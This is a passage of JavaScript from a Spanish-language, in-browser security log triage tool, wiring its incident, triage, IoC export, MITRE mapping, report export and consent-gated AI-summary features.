  let count = 0, bytes = 0;
  try {
    for (let i = 0; i < localStorage.length; i++) {
      const k = localStorage.key(i);
      if (!k || !k.startsWith(NS)) continue;
      count++; bytes += (localStorage.getItem(k) || '').length * 2;
    }
  } catch (_) {}
  const dsKeys = ['triage', 'pb', 'notes', 'marks'].filter((k) => DS_KEY && localStorage.getItem(NS + k + ':' + DS_KEY) != null).length;
  $('storageInfo').innerHTML = `<p data-style="margin:0 0 6px">${isUiEn() ? 'Data saved in this browser:' : 'Datos guardados en este navegador:'} <b>${count}</b> ${isUiEn() ? 'key(s)' : 'clave(s)'} · ~${fmtBytes(bytes)}. ${isUiEn() ? 'For this case:' : 'De este caso:'} <b>${dsKeys}</b> ${isUiEn() ? 'set(s) (triage, playbook, notes and marks).' : 'conjunto(s) (triage, playbook, notas y marcas).'}</p>
    <p data-style="margin:0">Se guardan por archivo (hash). El archivo de logs y los resultados completos no se almacenan: solo el triage, las notas, el playbook, las decisiones de contención, la verificación de hallazgos, el relevo de turno, los cambios conocidos, las fichas de equipo, las listas IOC locales, el último nombre de analista escrito (solo como sugerencia) y la configuración. Las listas de activos y la referencia de entidades son nombres guardados en este navegador.</p>`;
}
function renderDeps() {
  const s = libStatus();
  const v = (x) => x || 'no disponible';
  $('depsInfo').innerHTML = `<p data-style="margin:0 0 6px"><b>${isUiEn() ? 'Dependencies' : 'Dependencias'}</b> ${isUiEn() ? '(loaded from CDN; if they fail, the app warns in the header):' : '(se cargan de CDN; si fallan, la app avisa en la cabecera):'}</p>
    <div class="kv">
      <dt>XLSX</dt><dd>${s.xlsx ? esc(v(typeof XLSX !== 'undefined' && XLSX.version)) : '<span data-style="color:#fb7185">no cargada</span>'}</dd>
      <dt>Chart.js</dt><dd>${s.chart ? esc(v(typeof Chart !== 'undefined' && Chart.version)) : '<span data-style="color:#fb7185">no cargada</span>'}</dd>
      <dt>jsPDF</dt><dd>${s.pdf ? esc(v(window.jspdf && window.jspdf.version)) : '<span data-style="color:#fb7185">no cargada</span>'}</dd>
      <dt>Modo</dt><dd>local · sin backend · datos en memoria</dd>
    </div>`;
}
function setCfgInputs(cfg) {
  $$('#cfgGrid [data-cfg]').forEach((i) => { i.value = cfg[i.dataset.cfg]; });
  $('cfgPreset').value = '';
  $('cfgNote').textContent = 'Cambios sin aplicar.';
}
function buildConfigUI() {
  $('cfgGrid').innerHTML = CFG_GROUPS.map((g) => `<div class="cfg-block"><h4>${esc(g)}</h4><div class="map-grid">
    ${CFG_META.filter((m) => m.group === g).map((m) => `<label class="field" title="${esc(m.help)}"><span>${esc(m.label)}</span><input type="number" data-cfg="${m.key}" min="${m.min}" max="${m.max}" step="${m.key === 'factorAnomalia' || m.key === 'factorIP' ? '0.1' : '1'}" value="${CFG[m.key]}"><small>${esc(m.help)}</small></label>`).join('')}
  </div></div>`).join('');
  setCfgInputs(CFG);
}
function readCfgInputs() {
  const o = { ...CFG };
  $$('#cfgGrid [data-cfg]').forEach((i) => { o[i.dataset.cfg] = i.value === '' ? CFG[i.dataset.cfg] : +i.value; });
  return sanitizeCfg(o);
}
const PRESETS = {
  conservador: { ventanaFuerzaBruta: 10, umbralFallos: 8, umbralFallosAlto: 30, umbralCuentasIP: 4, umbralHosts: 4, umbralHostsAlto: 6, factorAnomalia: 3, minEventosAnomalia: 20, minEventosIP: 50, factorIP: 4, ventanaCorrelacion: 90 },
  equilibrado: { ...DEFAULT_CFG },
  agresivo: { ventanaFuerzaBruta: 10, umbralFallos: 3, umbralFallosAlto: 10, umbralCuentasIP: 2, umbralHosts: 2, umbralHostsAlto: 3, factorAnomalia: 1.7, minEventosAnomalia: 6, minEventosIP: 20, factorIP: 2.5, ventanaCorrelacion: 180 }
};

/* ---------- wiring ---------- */
function bindEvents() {
  /* tema / navegación / archivo */
  $('btnTheme').onclick = () => setTheme(document.body.classList.contains('light') ? 'dark' : 'light');
  $('btnMenu').onclick = () => document.body.classList.contains('nav-open') ? closeNav() : openNav();
  $('scrim').onclick = closeNav;
  $('btnHelp').onclick = helpModal;
  $('btnDemo').onclick = async () => { try { await loadDemo(); } catch (e) { console.error(e); toast('No se pudo cargar la demo.', 'err'); } };
  $('btnNew').onclick = () => $('file').click();
  $('drop').onclick = () => $('file').click();
  $('drop').onkeydown = (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); $('file').click(); } };
  ['dragenter', 'dragover'].forEach((ev) => document.addEventListener(ev, (e) => { e.preventDefault(); if (e.dataTransfer && [...(e.dataTransfer.types || [])].includes('Files')) $('drop').classList.add('over'); }));
  document.addEventListener('dragleave', (e) => { if (!e.relatedTarget) $('drop').classList.remove('over'); });
  document.addEventListener('drop', (e) => {
    e.preventDefault(); $('drop').classList.remove('over');
    const fl = e.dataTransfer && e.dataTransfer.files; if (fl && fl.length) handleFiles(fl);
  });
  $('file').onchange = (e) => { const fl = Array.from(e.target.files || []); e.target.value = ''; if (fl.length) handleFiles(fl); };

  /* modal */
  $('mclose').onclick = closeModal;
  $('modal').querySelector('.backdrop').onclick = closeModal;
  $('modal').addEventListener('keydown', (e) => {
    if (e.key === 'Escape') { e.preventDefault(); closeModal(); return; }
    if (e.key !== 'Tab') return;
    const f = $$('#modal button, #modal input, #modal select, #modal textarea, #modal a[href], #modal [tabindex]:not([tabindex="-1"])').filter((x) => x.offsetParent !== null);
    if (!f.length) return;
    const first = f[0], last = f[f.length - 1];
    if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
    else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
  });

  /* dashboard */
  $('gran').onchange = () => { if (analyzed) renderTrend(); };
  $('goInc').onclick = () => showTab('inc');

  /* incidentes */
  ['incSev', 'incState'].forEach((id) => { $(id).onchange = () => { incFilter.sev = $('incSev').value; incFilter.status = $('incState').value; incFilter.limit = 12; renderIncidentes(); }; });
  $('incQ').addEventListener('input', (() => { let t; return () => { clearTimeout(t); t = setTimeout(() => { incFilter.q = $('incQ').value; incFilter.limit = 12; renderIncidentes(); }, 180); }; })());
  $('incMore').onclick = () => { incFilter.limit += 12; renderIncidentes(); };
  $('incList').addEventListener('keydown', (e) => { if (e.key === 'Enter' && e.target.matches('[data-inc]')) openIncident(e.target.dataset.inc); });
  $('prio').addEventListener('keydown', (e) => { if (e.key === 'Enter' && e.target.matches('tr[data-inc]')) openIncident(e.target.dataset.inc); });

  /* correlación */
  $('gInc').onchange = renderGraph;
  $('gCenter').onchange = () => { gPos = {}; gDrag = null; renderGraph(); };
  $('gReset').onclick = () => { gPos = {}; gDrag = null; renderGraph(); };
  $('gAttack').onclick = () => {
    gAttackMode = !gAttackMode;
    $('gAttack').textContent = gAttackMode ? '🌌 Ver constelación' : '🕵️ Ver movimientos';
    $('gAttack').classList.toggle('on', gAttackMode);
    renderGraph();
  };
  $('gPng').onclick = graphPng;
  $('graph').addEventListener('pointerdown', (e) => {
    const node = e.target.closest('[data-gnode]');
    if (!node || e.button !== 0) return;
    gDrag = { key: node.dataset.gnode, sx: e.clientX, sy: e.clientY, ox: +node.dataset.x, oy: +node.dataset.y, moved: false };
    e.preventDefault();
  });
  document.addEventListener('pointermove', (e) => {
    if (!gDrag) return;
    const svg = $('graph').querySelector('svg'); if (!svg) return;
    const rect = svg.getBoundingClientRect(), vb = svg.viewBox.baseVal;
    const sc = vb.width / Math.max(1, rect.width);
    const dx = (e.clientX - gDrag.sx) * sc, dy = (e.clientY - gDrag.sy) * sc;
    if (Math.abs(dx) + Math.abs(dy) > 3) { gDrag.moved = true; gDragged = true; }
    gPos[gDrag.key] = { x: gDrag.ox + dx, y: gDrag.oy + dy };
    renderGraph();
  });
  document.addEventListener('pointerup', () => {
    if (!gDrag) return;
    const moved = gDrag.moved;
    gDrag = null;
    if (moved) setTimeout(() => { gDragged = false; }, 80);
  });
  $('graph').addEventListener('keydown', (e) => {
    const g = e.target.closest('[data-ent-type]');
    if (g && (e.key === 'Enter' || e.key === ' ')) { e.preventDefault(); openEntity(g.dataset.entType, g.dataset.entVal); }
  });

  /* explorador */
  $('q').addEventListener('input', () => { expState.page = 0; renderExplorerSoon(); });
  ['dFrom', 'dTo', 'sevSel', 'flagOnly'].forEach((id) => $(id).addEventListener('change', () => { expState.page = 0; renderExplorer(); }));
  $('qClear').onclick = () => { $('q').value = ''; $('dFrom').value = ''; $('dTo').value = ''; $('sevSel').value = ''; $('flagOnly').checked = false; expState.page = 0; renderExplorer(); };
  $('pageSize').onchange = () => { expState.pageSize = +$('pageSize').value || 50; expState.page = 0; renderExplorer(); };
  $('first').onclick = () => { expState.page = 0; renderExplorer(); };
  $('prev').onclick = () => { expState.page = Math.max(0, expState.page - 1); renderExplorer(); };
  $('next').onclick = () => { expState.page++; renderExplorer(); };
  $('last').onclick = () => { expState.page = Math.max(0, Math.ceil(EXPL.length / expState.pageSize) - 1); renderExplorer(); };
  $('expBody').addEventListener('keydown', (e) => {
    if (e.key === 'Enter' && e.target.matches('tr[data-id]')) openEvent(+e.target.dataset.id);
  });
  $$('th.sort').forEach((th) => {
    th.tabIndex = 0;
    const go = () => {
      if (expState.sortKey === th.dataset.s) expState.dir *= -1; else { expState.sortKey = th.dataset.s; expState.dir = 1; }
      expState.page = 0; renderExplorer();
    };
    th.onclick = go;
    th.onkeydown = (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); go(); } };
  });
  $('expCopy').onclick = () => {
    if (!EXPL.length) { toast('Sin resultados para copiar.', 'warn'); return; }
    const rows = [['Fecha/hora', 'Usuario', 'IP', 'Origen', 'Destino', 'Departamento', 'EventID', 'Acción', 'Riesgo'], ...EXPL.map((e) => [e.aprox ? '' : fmt(e.ts), e.user, e.ip, e.host, e.dest, e.dept, e.eid, e.detail, (FLAG[e.id] || {}).sev || ''])];
    copyText(rows.map((r) => r.join('\t')).join('\n'));
  };
  $('expCsv').onclick = () => {
    if (!EXPL.length) { toast('Sin resultados para exportar.', 'warn'); return; }
    download(`registros_filtrados_${stamp()}.csv`, toCsv([
      ['Fecha/hora', 'Usuario', 'IP', 'Origen', 'Destino', 'Departamento', 'Hoja', 'EventID', 'Acción', 'Proceso', 'Riesgo'],
      ...EXPL.map((e) => [e.aprox ? '' : fmt(e.ts), e.user, e.ip, e.host, e.dest, e.dept, e.sheet, e.eid, e.action, e.proc, (FLAG[e.id] || {}).sev || ''])
    ]));
    toast('CSV exportado', 'ok');
  };
  $('expPdf').onclick = () => {
    if (!libStatus().pdf) { toast('jsPDF no está disponible.', 'err'); return; }
    if (!EXPL.length) { toast('Sin resultados para exportar.', 'warn'); return; }
    const { jsPDF } = window.jspdf;
    const doc = new jsPDF({ unit: 'mm', format: 'a4' });
    const P = pdfWriter(doc);
    P.line('Registros filtrados', { size: 14, bold: true, gap: 2 });
    P.line(`${fmtN(EXPL.length)} registro(s) · Búsqueda: ${$('q').value || 'ninguna'} · Desde ${$('dFrom').value || '—'} hasta ${$('dTo').value || '—'} · Criticidad: ${$('sevSel').value || 'todas'}`, { size: 8, gap: 3 });
    EXPL.slice(0, 1200).forEach((e) => P.line(`${e.aprox ? 'sin fecha' : fmt(e.ts)} | ${e.user} | ${e.ip} | ${e.host} → ${e.dest || '—'} | ${e.eid} | ${e.detail} | ${(FLAG[e.id] || {}).sev || '—'}`, { size: 7 }));
    if (EXPL.length > 1200) P.line(`Se muestran 1200 de ${EXPL.length}; exporta CSV para el total.`, { size: 8 });
    P.footer();
    doc.save(`registros_filtrados_${stamp()}.pdf`);
    toast('PDF de registros generado', 'ok');
  };

  /* entidades */
  $('entType').onchange = () => { entType = $('entType').value; renderEntities(); };

  /* MITRE */
  $('mInc').onchange = () => { mTac = null; markDirty('mitre'); renderMitre(); };

  /* IoC */
  $('iocQ').addEventListener('input', (() => { let t; return () => { clearTimeout(t); t = setTimeout(() => { iocState.q = $('iocQ').value; renderIoc(); }, 150); }; })());
  $('iocDefang').onchange = () => { iocState.defang = $('iocDefang').checked; renderIoc(); };
  $('iocExt').onchange = () => { iocState.external = $('iocExt').checked; renderIoc(); };
  $('iocCsv').onclick = () => {
    const rows = [['Tipo', 'Valor', 'Eventos', 'Privada', 'Defang']];
    Object.entries(IOC).forEach(([k, v]) => v.forEach((x) => rows.push([k, x, iocCount(k, x), k === 'IP' && isPrivate(x) ? 'sí' : 'no', iocState.defang && ['IP', 'URL', 'Dominio', 'Hash'].includes(k) ? defang(x) : x])));
    download(`ioc_${stamp()}.csv`, toCsv(rows)); toast('IoC exportados', 'ok');
  };
  $('iocJson').onclick = () => download(`ioc_${stamp()}.json`, JSON.stringify({ generado: new Date().toISOString(), fuente: srcName, sha256: FILE_HASH, ioc: IOC }, null, 2), 'application/json');

  /* triage */
  $('triStatus').onchange = () => { triFilter.status = $('triStatus').value; triFilter.limit = 100; renderTriage(); };
  $('triSev').onchange = () => { triFilter.sev = $('triSev').value; triFilter.limit = 100; renderTriage(); };
  $('triQ').addEventListener('input', (() => { let t; return () => { clearTimeout(t); t = setTimeout(() => { triFilter.q = $('triQ').value; triFilter.limit = 100; renderTriage(); }, 160); }; })());
  $('triMore').onclick = () => { triFilter.limit += 100; renderTriage(); };
  $('triAll').onchange = () => {
    const boxes = $$('#triBody [data-check]');
    boxes.forEach((b) => { b.checked = $('triAll').checked; if (b.checked) triChecked.add(b.dataset.check); else triChecked.delete(b.dataset.check); });
  };
  $('triApply').onclick = () => {
    if (!triChecked.size) { toast('Selecciona al menos un hallazgo.', 'warn'); return; }
    const st = $('triBulk').value;
    const mot = esCierre(st) ? pedirMotivo(st) : '';
    if (esCierre(st) && !mot) { toast('El cierre requiere un motivo. No se aplicó ningún cambio.', 'warn', 6000); return; }
    triChecked.forEach((k) => { TRI[k] = { ...(TRI[k] || {}), estado: st, ...(mot ? { motivo: mot } : {}) }; marcarTiempos(k); });
    auditLog('Estado de triage (masivo)', triChecked.size + ' hallazgo(s) → ' + st + (mot ? ' (motivo: ' + mot + ')' : ''));
    saveTriageSoon(); triChecked.clear(); markDirty('dash', 'inc', 'triage', 'ent', 'rep'); renderTriage(); updateSideStats();
    toast(`${st}: actualizados`, 'ok');
  };
  $('triBody').addEventListener('change', (e) => {
    const t = e.target.closest('[data-tkey]');
    if (t) { const prevE = (TRI[t.dataset.tkey] || {}).estado || 'Nuevo'; const mot = pedirMotivo(t.value); if (esCierre(t.value) && !mot) { t.value = prevE; return; } auditLog('Estado de triage', findingLabel(t.dataset.tkey) + ' → ' + t.value + (mot ? ' (motivo: ' + mot + ')' : '')); TRI[t.dataset.tkey] = { ...(TRI[t.dataset.tkey] || {}), estado: t.value, ...(mot ? { motivo: mot } : {}) }; marcarTiempos(t.dataset.tkey); actualizarPlazo(t.dataset.tkey); saveTriageSoon(); markDirty('dash', 'inc', 'ent', 'rep'); updateSideStats(); if (triFilter.status) renderTriage(); else updateTriageCounts(); return; }
    const rsp = e.target.closest('[data-resp]');
    if (rsp) { const k = rsp.dataset.resp; const v = rsp.value.trim(); const t0 = TRI[k] || {}; TRI[k] = { ...t0, responsable: v, ...(v && !t0.asignado ? { asignado: new Date().toISOString() } : {}) }; if (!v) delete TRI[k].asignado; saveTriageSoon(); renderTriage(); return; }
    const c = e.target.closest('[data-check]');
    if (c) { if (c.checked) triChecked.add(c.dataset.check); else triChecked.delete(c.dataset.check); }
  });
  $('triBody').addEventListener('input', (e) => {
    const n = e.target.closest('[data-nkey]');
    if (n) { TRI[n.dataset.nkey] = { ...(TRI[n.dataset.nkey] || {}), nota: n.value }; saveTriageSoon(); markDirty('rep'); }
  });
  $('triCsv').onclick = () => download(`hallazgos_${stamp()}.csv`, toCsv([csvHead(['ID', 'Criticidad', 'Categoría', 'Título', 'MITRE', 'Evidencias', 'Estado', 'Nota']), ...FINDINGS.map((f) => csvFindingRow(f))]) , 'text/csv;charset=utf-8');

  /* informe */
  $('entidad').addEventListener('input', (() => { let t; return () => { clearTimeout(t); t = setTimeout(() => { markDirty('rep'); if (currentTab() === 'rep') renderReport(); }, 350); }; })());
  $('repPrint').onclick = () => { showTab('rep'); renderReport(); setTimeout(() => window.print(), 180); };
  $('repMd').onclick = () => { download(`informe_${stamp()}.md`, reportMarkdown(), 'text/markdown;charset=utf-8'); toast('Markdown descargado', 'ok'); };
  $('repCsv').onclick = () => download(`hallazgos_${stamp()}.csv`, toCsv([csvHead(['ID', 'Criticidad', 'Categoría', 'Título', 'MITRE', 'Evidencias', 'Estado', 'Nota']), ...FINDINGS.map((f) => csvFindingRow(f))]));
  $('repJson').onclick = () => download(`caso_${stamp()}.json`, JSON.stringify({
    version: VERSION, generado: new Date().toISOString(), fuente: srcName, sha256: FILE_HASH, configuracion: CFG, allowlist: ALLOW,
    calidad: { ...calidad(), fields: undefined }, incidentes: INCIDENTS.map((i) => ({ id: i.id, titulo: i.title, criticidad: i.sev, riesgo: i.risk, estado: estadoInterno(i), ficha: Object.fromEntries(fichaInterna(i)), tacticas: i.tactics, plan: Object.fromEntries(planFases(i)) })),
    hallazgos: FINDINGS.map((f) => ({ id: f.id, criticidad: f.sev, categoria: f.cat, titulo: f.title, mitre: f.mitre, descripcion: f.desc, justificacion: f.justification, remediacion: f.accion, evidencias: f.evidenceTotal, estado: estadoFinding(f.key), nota: (TRI[f.key] || {}).nota || '' })),
    ioc: IOC, triage: TRI, notas: NOTES, playbook: PB, marcas: MARKS, contencion: CONT, relevo: RELEVO
  }, null, 2), 'application/json');
  $('pdf').onclick = exportPdf;
  $('repAi').onclick = async () => {
    if (!analyzed) { toast('Primero analiza datos.', 'warn'); return; }
    const p = aiInfo();
    if (p.kind === 'local') { toast('Elige un proveedor de IA en el Asistente IA o usa el resumen automático.', 'warn'); showTab('ia'); return; }
    if (p.needsKey && !aiKey) { toast(`Pega una API key de ${p.label} en el Asistente IA.`, 'warn'); showTab('ia'); return; }
    if (!$('aiConsent').checked) { toast('Marca la casilla de consentimiento en el Asistente IA.', 'warn'); showTab('ia'); return; }
    $('repAi').disabled = true; $('repAi').textContent = 'Redactando…';
    try {
      chatMsgs.push({ role: 'user', content: 'Redacta un resumen ejecutivo de máximo 180 palabras usando solo el contexto.' });
      const text = await callAI('Redacta un resumen ejecutivo de máximo 180 palabras usando solo este contexto. No inventes datos.');
      chatMsgs.push({ role: 'assistant', content: text });
      iaResumen = text; iaUsada = true; markDirty('rep'); renderReport(); toast('Resumen ejecutivo generado', 'ok');
    } catch (e) { toast(e.message || 'Error de la API', 'err', 7000); }
    finally { $('repAi').disabled = false; $('repAi').textContent = iaResumen ? '🤖 Regenerar resumen IA' : '🤖 Resumen IA'; }
  };

  /* IA */
  $('aiProvider').onchange = () => applyAIProvider($('aiProvider').value);
  $('apikey').addEventListener('input', () => { aiKey = $('apikey').value.trim(); aiKeys[aiProvider] = aiKey; updateAiChars(); });
  $('aiConsent').onchange = updateAiChars;
  $('aiModel').onchange = () => { aiModels[aiProvider] = $('aiModel').value; lsSet('aiModels', aiModels); updateAiChars(); };
  $('aiClear').onclick = () => { aiKey = ''; aiKeys[aiProvider] = ''; $('apikey').value = ''; updateAiChars(); toast('Key eliminada de esta pestaña', 'ok'); };
  $('aiReset').onclick = () => { chatMsgs = []; $('chat').innerHTML = ''; toast('Conversación limpiada', 'ok'); };
  $('send').onclick = () => { const t = $('chatIn').value.trim(); if (t) { $('chatIn').value = ''; askAI(t); } };
  $('chatIn').onkeydown = (e) => { if (e.key === 'Enter') $('send').click(); };
  $$('[data-q]').forEach((b) => { b.onclick = () => askAI(b.dataset.q); });

  /* ajustes */
  $('mapping').addEventListener('change', (e) => {
    const s = e.target.closest('[data-map]'); if (!s) return;
    map[s.dataset.map] = s.value;
    toast('Mapeo actualizado; re-analizando…', 'ok', 1800);
    analyze({ goDash: false }); markDirty('ajustes', 'dash');
  });
  $('resetMap').onclick = () => { autoMap(); renderMapping(); toast('Mapeo automático restablecido', 'ok'); if (RAW.length) analyze({ goDash: false }); };
  $('cfgPreset').onchange = () => {
    const p = PRESETS[$('cfgPreset').value]; if (!p) return;
    setCfgInputs(sanitizeCfg({ ...CFG, ...p }));
    $('cfgNote').textContent = 'Perfil cargado. Pulsa “Aplicar y re-analizar”.';
  };
  $('applyCfg').onclick = () => {
    CFG = readCfgInputs(); lsSet('config', CFG);
    $('cfgNote').textContent = 'Configuración aplicada.';
    toast('Umbrales aplicados', 'ok');
    markDirty('ajustes', 'dash');
    if (RAW.length) analyze({ goDash: false });
  };
  $('resetCfg').onclick = () => { CFG = { ...DEFAULT_CFG }; lsSet('config', CFG); buildConfigUI(); $('cfgNote').textContent = 'Valores por defecto.'; if (RAW.length) analyze({ goDash: false }); };
  $('applyAllow').onclick = () => {
    ALLOW = { users: parseAllow($('allowUsers').value), ips: parseAllow($('allowIps').value), hosts: parseAllow($('allowHosts').value) };
    lsSet('allow', ALLOW);
    toast('Listas de exclusión guardadas', 'ok');
    if (RAW.length) analyze({ goDash: false });
    renderAllow();
  };
  if ($('baseSave')) $('baseSave').onclick = () => {
    if (!analyzed) { toast('Analiza un archivo antes de guardar la referencia.', 'warn'); return; }
    lsSet('baseRef', { t: new Date().toISOString(), ...entidadesActuales() });
    renderBase(); toast('Referencia guardada.', 'ok');
  };
  if ($('baseClear')) $('baseClear').onclick = () => { lsSet('baseRef', null); renderBase(); toast('Referencia borrada.', 'ok'); };
  if ($('applyAssets')) $('applyAssets').onclick = () => {
    ACTIVOS = { hosts: parseAllow($('critHosts').value), users: parseAllow($('privUsers').value) };
    lsSet('activos', ACTIVOS);
    $('assetsNote').textContent = `${ACTIVOS.hosts.length} equipo(s) y ${ACTIVOS.users.length} cuenta(s) de contexto.`;
    if (RAW.length) analyze({ goDash: false });
  };
  $('btnClearStore').onclick = () => {
    if (!confirm('Se borrarán el triage, las notas, el playbook, las marcas, la contención y el relevo de turno de este caso en este navegador. ¿Continuar?')) return;
    if (!DS_KEY) { toast('No hay un caso activo.', 'warn'); return; }
    ['triage', 'pb', 'notes', 'marks', 'cont', 'relevo'].forEach((k) => lsDel(k + ':' + DS_KEY));
    TRI = {}; PB = {}; NOTES = { inc: {}, ev: {}, sb: {} }; MARKS = {}; CONT = {}; RELEVO = {};
    toast('Datos del caso borrados', 'ok');
    if (analyzed) { markDirty('dash', 'inc', 'triage', 'mitre', 'rep'); renderTriage(); renderIncidentes(); }
    renderStorage();
  };

  /* delegación global para contenido dinámico */
  document.addEventListener('click', (e) => {
    if (gDragged) { gDragged = false; return; }
    const go = e.target.closest('[data-go]'); if (go) { showTab(go.dataset.go); return; }
    const ci = e.target.closest('[data-open-inc]'); if (ci) { if (!$('modal').hidden) closeModal(); openIncident(ci.dataset.openInc); return; }
    const it = e.target.closest('[data-inc]'); if (it) { if (!$('modal').hidden) closeModal(); openIncident(it.dataset.inc); return; }
    const ce = e.target.closest('[data-open-events]'); if (ce) { const inc = INCIDENTS.find((i) => i.id === ce.dataset.openEvents); if (inc) { if (!$('modal').hidden) closeModal(); openIncidentEvents(inc); } return; }
    const ir = e.target.closest('[data-inc-reset]'); if (ir) { clearIncidentFilters(); return; }
    const mi = e.target.closest('[data-map-inc]'); if (mi) {
      const inc = INCIDENTS.find((i) => i.id === mi.dataset.mapInc);
      if (!inc) return;
      if (!$('modal').hidden) closeModal();
      $('mInc').value = inc.id; mTac = null; SB.ds = null; SB.incKey = null; markDirty('mitre'); showTab('mitre');
      return;
    }
    const fk = e.target.closest('[data-fkey]'); if (fk) { openFinding(fk.dataset.fkey); return; }
    const cf = e.target.closest('[data-copy-finding]'); if (cf) { copyFindingSummary(cf.dataset.copyFinding); return; }
    const cin = e.target.closest('[data-copy-inc]'); if (cin) { copyIncidentSummary(cin.dataset.copyInc); return; }
    const cev = e.target.closest('[data-copy-event]'); if (cev) { const ev = EVT[+cev.dataset.copyEvent]; if (ev) copyText(JSON.stringify(ev, null, 2)); return; }
    const cp = e.target.closest('[data-copy]'); if (cp) { copyText(cp.dataset.copy); return; }
    const is = e.target.closest('[data-inc-scope]'); if (is) { descargarAlcance(is.dataset.incScope); return; }
    const ca = e.target.closest('[data-cont-add]'); if (ca) { registrarContencion(ca.dataset.contAdd); return; }
    const oe = e.target.closest('[data-open-entity]'); if (oe) { if (!$('modal').hidden) closeModal(); openEntity(oe.dataset.openEntity, oe.dataset.entityVal); return; }
    const ef = e.target.closest('[data-explo-field]'); if (ef) { if (!$('modal').hidden) closeModal(); setExplorerQuery(`${ef.dataset.exploField}:"${ef.dataset.exploValue}"`); return; }
    const il = e.target.closest('[data-ioc-list]'); if (il) { openIocList(il.dataset.iocList); return; }
    const cs = e.target.closest('[data-cat-steps]'); if (cs) { openStepsFor('cat', cs.dataset.catSteps); return; }
    const ts = e.target.closest('[data-tac-steps]'); if (ts) { openStepsFor('tac', ts.dataset.tacSteps); return; }
    const ga = e.target.closest('[data-g-attack]'); if (ga) { if (!$('modal').hidden) closeModal(); gAttackMode = true; $('gAttack').textContent = '🌌 Ver constelación'; $('gAttack').classList.add('on'); showTab('grafo'); renderGraph(); return; }
    const atk = e.target.closest('[data-attack-step]'); if (atk) { const st = ATTACK_STEPS.find((x) => String(x.n) === String(atk.dataset.attackStep)); if (st) openAttackStep(st); return; }
    const ex = e.target.closest('[data-explain]'); if (ex) { showTab('ia'); askAI(`Explica el hallazgo ${ex.dataset.explain} con base solo en sus datos: qué significa, qué validar y qué falsos positivos son posibles.`); return; }
    const er = e.target.closest('tr[data-id]'); if (er) { openEvent(+er.dataset.id); return; }
    const en = e.target.closest('[data-ent-type]');
    if (en) { openEntity(en.dataset.entType, en.dataset.entVal); return; }
  });

  /* sandbox: delegación e interacción */
  (function sbInit() {
    const box = $('tmap'); if (!box) return;
    const ratio = () => { const svg = $('sbSvg'); return svg && svg.getBoundingClientRect().width ? SB_W / svg.getBoundingClientRect().width : 1; };
    box.addEventListener('pointerdown', (e) => {
      if (e.button !== 0) return;
      if (e.target.closest('#sbPlayBar')) return;
      if (SB.play && SB.play.playing) sbPausePlay();
      const nd = e.target.closest('[data-node]');
      if (nd && SB.g) {
        const n = SB.g.nodes[nd.dataset.node];
        if (n) { SB.drag = { key: n.key, sx: e.clientX, sy: e.clientY, ox: n.x, oy: n.y }; SB.moved = false; e.preventDefault(); }
      } else if (e.target.classList.contains('bg')) {
        SB.pan = { sx: e.clientX, sy: e.clientY, px: SB.px, py: SB.py }; SB.moved = false; e.preventDefault();
      }
    });
    let sbRaf = 0;
    const scheduleSbMap = () => { if (!sbRaf) sbRaf = requestAnimationFrame(() => { sbRaf = 0; renderSbMap(); }); };
    window.addEventListener('pointermove', (e) => {
      if (!SB.drag && !SB.pan) return;
      const r = ratio();
      if (SB.drag) {
        const dx = (e.clientX - SB.drag.sx) * r / SB.zoom, dy = (e.clientY - SB.drag.sy) * r / SB.zoom;
        if (Math.abs(dx) + Math.abs(dy) > 2) SB.moved = true;
        SB.pos[SB.drag.key] = { x: SB.drag.ox + dx, y: SB.drag.oy + dy };
        scheduleSbMap();
      } else {
        const dx = (e.clientX - SB.pan.sx) * r, dy = (e.clientY - SB.pan.sy) * r;
        if (Math.abs(dx) + Math.abs(dy) > 2) SB.moved = true;
        SB.px = SB.pan.px + dx; SB.py = SB.pan.py + dy;
        scheduleSbMap();
      }
    });
    window.addEventListener('pointerup', () => { SB.drag = null; SB.pan = null; });
    box.addEventListener('wheel', (e) => {
      const svg = $('sbSvg'); if (!svg) return;
      e.preventDefault();
      if (SB.play && SB.play.playing) sbPausePlay();
      const rect = svg.getBoundingClientRect();
      const mx = (e.clientX - rect.left) * (SB_W / (rect.width || SB_W));
      const my = (e.clientY - rect.top) * (SB_H / (rect.height || SB_H));
      const old = SB.zoom, nz = clamp(old * (e.deltaY < 0 ? 1.12 : 0.89), 0.4, 3);
      SB.px = mx - (mx - SB.px) * (nz / old);
      SB.py = my - (my - SB.py) * (nz / old);
      SB.zoom = nz;
      renderSbMap();
    }, { passive: false });
    box.addEventListener('change', (e) => {
      if (e.target.id === 'sbFilt') { SB.filt = e.target.value; if (SB.play && SB.play.playing) sbPausePlay(); sbRefresh(); return; }
      if (e.target.id === 'sbPlayMode' && SB.play) {
        SB.play.mode = e.target.value;
        sbPausePlay();
        SB.play.i = -1; SB.playIds = null; SB.playNodes = null;
        sbBuildPlaySteps(); sbRenderPlay(); renderSbMap();
      }
      if (e.target.id === 'sbSpeed' && SB.play) {
        SB.play.speed = +e.target.value || 1;
      }
    });
    box.addEventListener('input', (e) => {
      if (e.target.id === 'sbNote') {
        const k = SB.incKey + '|' + e.target.dataset.key;
        if (!NOTES.sb) NOTES.sb = {};
        NOTES.sb[k] = e.target.value; saveNotesSoon(); auditNote('sb:' + k, 'Nota de nodo del sandbox');
      }
      if (e.target.id === 'sbSeek' && SB.play) {
        const step = +e.target.value;
        sbPausePlay();
        sbSetPlayStep(step);
      }
    });
    box.addEventListener('click', (e) => {
      if (SB.moved) { SB.moved = false; return; }
      const tb = e.target.closest('[data-sb-tab]');
      if (tb) {
        const root = tb.closest('#sbInfo') || document;
        root.querySelectorAll('[data-sb-tab]').forEach((b) => b.classList.toggle('on', b === tb));
        root.querySelectorAll('[data-sb-panel]').forEach((p) => { p.hidden = p.dataset.sbPanel !== tb.dataset.sbTab; });
        return;
      }
      const exitPlay = () => { if (SB.play && SB.play.i >= 0) sbClearPlay(); };
      if (e.target.closest('[data-tac-clear]')) {
        mTac = null;
        if (SB.play) { sbPausePlay(); sbBuildPlaySteps(); SB.play.i = -1; SB.play.animT = 0; SB.play.stepAt = 0; SB.playIds = null; SB.playNodes = null; SB.playRoute = null; SB.playHistory = null; SB.playSeen = null; }
        renderMitre(); return;
      }
      const play = e.target.closest('[data-play]');
      if (play) {
        const a = play.dataset.play;
        if (a === 'toggle') sbPlayToggle();
        else if (a === 'clear') sbClearPlay();
